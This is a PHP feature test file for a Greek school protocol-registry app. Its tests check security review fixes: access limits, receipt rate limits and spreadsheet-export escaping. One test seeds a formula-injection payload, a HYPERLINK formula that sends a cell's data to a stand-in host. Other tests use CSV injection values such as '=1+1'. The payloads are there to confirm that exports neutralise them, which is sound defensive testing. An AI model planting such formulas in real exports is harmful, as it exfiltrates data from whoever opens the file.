<?php

namespace Tests\Feature;

use App\Livewire\AuditHistory;
use App\Livewire\EmailInbox;
use App\Livewire\FolderAdmin;
use App\Livewire\ProtocolForm;
use App\Models\Protocol;
use App\Services\NumberGaps;
use App\Services\Protocols\ProtocolWriter;
use App\Services\Search\QueryParser;
use Illuminate\Auth\Access\AuthorizationException;
use Livewire\Livewire;
use Maatwebsite\Excel\Facades\Excel;
use Tests\Support\FakeMailbox;

/**
 * Z17c (second security review): what one user's actions may do to protocols they may not see or change, to the
 * people who open an export, and to everybody's server.
 */
class AccessAndLimitsTest extends FeatureTestCase
{
    /** «Σχετικοί αριθμοί» on save wrote into every protocol named, also those a limited writer may not open */
    public function test_related_numbers_are_written_only_into_protocols_the_saver_may_see(): void
    {
        $this->setting('saveCycleSxetiko', 1);
        $this->setting('limitProtocolAccessList', 1);
        $other = Protocol::factory()->number(1)->create(['user_id' => $this->writer()->id, 'sxetiko' => null]);
        $writer = $this->writer();
        $own = Protocol::factory()->number(2)->create(['user_id' => $writer->id]);

        $result = $this->saveProtocol($writer, ['sxetiko' => "1/{$other->etos}", 'fakelos' => 'Φ.1'], $own);

        $this->assertNull($other->fresh()->sxetiko, 'a protocol the writer may not see is untouched');
        $this->assertSame("1/{$other->etos}", $result->protocol->fresh()->sxetiko, 'their own keeps what they typed');

        $this->saveProtocol($this->admin(), ['sxetiko' => "1/{$other->etos}", 'fakelos' => 'Φ.1'], $own->fresh());
        $this->assertSame("2/{$own->etos}", $other->fresh()->sxetiko, 'someone who may see it still links both ways');
    }

    /** A receipt mails any address through the school's server: at most 30 an hour per user */
    public function test_receipts_are_limited_per_user(): void
    {
        $p = Protocol::factory()->number(1)->create(['paratiriseis' => null, 'thema' => 'Θέμα', 'user_id' => $this->writer()->id]);
        $writers = app(ProtocolWriter::class);

        $admin = $this->admin();
        $this->actingAs($admin);   // the receipt names who sends it
        for ($i = 0; $i < ProtocolWriter::RECEIPTS_PER_HOUR; $i++) {
            $writers->emailReceipt($admin, $p->fresh(), 'parent@example.org');
        }
        $this->expectException(AuthorizationException::class);
        $writers->emailReceipt($admin, $p->fresh(), 'parent@example.org');
    }

    /**
     * Z33 (C17): the receipt sent with a save (a new protocol's «Αποστολή απόδειξης στο email», the inbox's
     * «Καταχώριση και απόδειξη») is limited per user too: it went to any address with no limit. The protocol is saved;
     * the receipt waits, with a warning, for the button later.
     */
    public function test_receipts_sent_on_save_are_limited_per_user_and_the_save_stays(): void
    {
        $writer = $this->writer();
        for ($i = 0; $i < ProtocolWriter::RECEIPTS_ON_SAVE_PER_HOUR; $i++) {
            \Illuminate\Support\Facades\RateLimiter::hit('receipt-save:'.$writer->id, 3600);
        }

        $result = $this->saveProtocol($writer, ['thema' => 'Χωρίς απόδειξη πια', 'reply_to_email' => 'parent@example.org']);

        $this->assertTrue($result->protocol->exists);
        $this->assertCount(0, $this->sentMails());
        $this->assertSame([ProtocolWriter::RECEIPT_ON_SAVE_LIMITED], $result->warnings);
        $this->assertStringNotContainsString('απόδειξη παραλαβής', (string) $result->protocol->fresh()->paratiriseis);

        $other = $this->writer();
        $this->saveProtocol($other, ['thema' => 'Με απόδειξη', 'reply_to_email' => 'parent@example.org']);
        $this->assertCount(1, $this->sentMails(), 'the limit is per user');
    }

    /**
     * Z33 review (R13): the warning pointed to «Αποστολή απόδειξης», which a saved protocol does not have (its section is
     * «Απόδειξη παραλαβής με email», its button «Αποστολή»), and read «Στείλτε τη αργότερα».
     */
    public function test_the_receipt_limit_warning_names_what_the_saved_protocol_shows(): void
    {
        $writer = $this->writer();
        $p = $this->saveProtocol($writer, ['thema' => 'Χωρίς απόδειξη'])->protocol;
        $this->assertStringContainsString('Στείλτε την αργότερα', ProtocolWriter::RECEIPT_ON_SAVE_LIMITED);

        preg_match_all('/«([^»]+)»/u', ProtocolWriter::RECEIPT_ON_SAVE_LIMITED, $names);
        $this->assertNotEmpty($names[1]);
        $page = Livewire::actingAs($writer)->test(\App\Livewire\ProtocolForm::class, ['protocol' => $p]);
        foreach ($names[1] as $name) {
            $page->assertSeeHtml('>' . e($name) . '<');
        }
    }

    /** A page left open after the user lost the inbox no longer re-renders the e-mails */
    public function test_the_inbox_checks_access_on_every_request(): void
    {
        $this->setting('defaultImapEmail', 'default');
        config(['imap.deferred_inbox' => false]);
        $mailbox = FakeMailbox::install($this->app);
        $mailbox->messages = [1 => file_get_contents(glob(base_path('tests/fixtures/emails/synthetic/*.eml'))[0])];
        $writer = $this->writer();

        $page = Livewire::actingAs($writer)->test(EmailInbox::class)->assertOk();
        $this->setting('allowedEmailUsers', 'somebody-else');

        $page->set('forms.1.thema', 'x')->assertForbidden();
    }

    public function test_the_folders_page_needs_a_user_and_counts_only_what_a_limited_user_sees(): void
    {
        $this->setting('limitProtocolAccessList', 1);
        $reader = $this->reader();
        Protocol::factory()->number(1)->create(['fakelos' => 'Φ.1', 'user_id' => $this->writer()->id]);
        Protocol::factory()->number(2)->create(['fakelos' => 'Φ.1', 'user_id' => $reader->id]);

        $counts = app(\App\Services\Folders\FolderCatalog::class)->protocolCounts($reader);
        $this->assertSame(1, $counts['φ.1'] ?? 0, 'only their own');
        $this->assertSame(2, app(\App\Services\Folders\FolderCatalog::class)->protocolCounts($this->admin())['φ.1']);

        auth()->logout();
        Livewire::test(FolderAdmin::class)->assertForbidden();
    }

    /** The Excel file keeps a subject that starts with «=» as text, not a working formula */
    public function test_the_excel_file_has_no_formulas_from_users_text(): void
    {
        Protocol::factory()->number(1, 2026)->create(['thema' => '=HYPERLINK("https://x.example/?d="&C5,"Άνοιγμα")',
            'in_paraliptis' => '=1+1', 'protocoldate' => '2026-03-04']);
        Excel::fake();
        $this->actingAs($this->admin())->get('/printed?etosForMany=2026&target=xls');
        Excel::matchByRegex();
        Excel::assertDownloaded('/\.xlsx$/u', function (\App\Exports\ProtocolExport $export) {
            $book = (new \PhpOffice\PhpSpreadsheet\Reader\Html())->loadFromString($export->view()->render());
            $types = [];
            foreach ($book->getActiveSheet()->getCellCollection()->getCoordinates() as $coordinate) {
                $cell = $book->getActiveSheet()->getCell($coordinate);
                if (str_starts_with((string) $cell->getValue(), '=')) {
                    $types[] = $cell->getDataType();
                }
            }
            $this->assertSame(['s', 's'], $types, 'both texts stay text');

            return true;
        });
    }

    public function test_the_audit_csv_keeps_formulas_as_text(): void
    {
        foreach (['=1+1' => "'=1+1", '+30' => "'+30", '-x' => "'-x", '@SUM(A1)' => "'@SUM(A1)", 'Θέμα' => 'Θέμα', '02/12/2026' => '02/12/2026'] as $in => $out) {
            $this->assertSame($out, AuditHistory::csvText($in), $in);
        }
    }

    /** A search of thousands of words used at most 12 of them, and says so */
    public function test_a_search_uses_at_most_a_few_words(): void
    {
        $parser = new QueryParser();
        $c = $parser->parse(implode(' ', array_map(fn ($i) => "λέξη$i", range(1, 40))));

        $this->assertCount(QueryParser::MAX_WORDS, $c->words);
        $this->assertStringContainsString('28 ακόμη λέξεις', implode(' ', $parser->ignored));

        $parser->parse(str_repeat('α', 5000));
        $this->assertNotEmpty($parser->ignored, 'a text over the limit is cut, and said');

        $this->actingAs($this->reader())->get('/search?q='.urlencode(str_repeat('λέξη ', 2000)))->assertOk();
    }

    /** A mistyped huge number cannot be saved, and the gap check does not list every number before one */
    public function test_a_huge_number_is_refused_and_gaps_ignore_runs_that_are_typos(): void
    {
        $this->setting('protocolValidate', 0);
        $errors = $this->saveErrors(fn () => $this->saveProtocol($this->admin(), ['protocolnum' => '99999999', 'protocolnum_proposed' => '1', 'fakelos' => 'Φ.1']));
        $this->assertArrayHasKey('protocolnum', $errors);

        $this->setting('firstProtocolNum', 1);
        foreach ([1, 3, 50000] as $n) {   // e.g. typed before Z17c
            Protocol::factory()->number($n, (int) now()->year)->create(['protocoldate' => now()->toDateString()]);
        }
        $gaps = (new NumberGaps())->find();
        $this->assertSame([2], $gaps[(int) now()->year] ?? null, 'the run up to 50000 is a typo, not 49,996 missing protocols');
        $between = (new NumberGaps())->between(now()->subDay(), now()->addDay());
        $this->assertSame([2], $between[(int) now()->year] ?? null);
    }

    /** The delete button's rule (number unlocked) holds on the server too */
    public function test_delete_follows_the_button_s_rule(): void
    {
        $this->setting('protocolValidate', 1);
        $p = Protocol::factory()->number(1)->create();
        Livewire::actingAs($this->admin())->test(ProtocolForm::class, ['protocol' => $p])->call('deleteProtocol')->assertForbidden();
        $this->assertNotNull($p->fresh());
    }
}
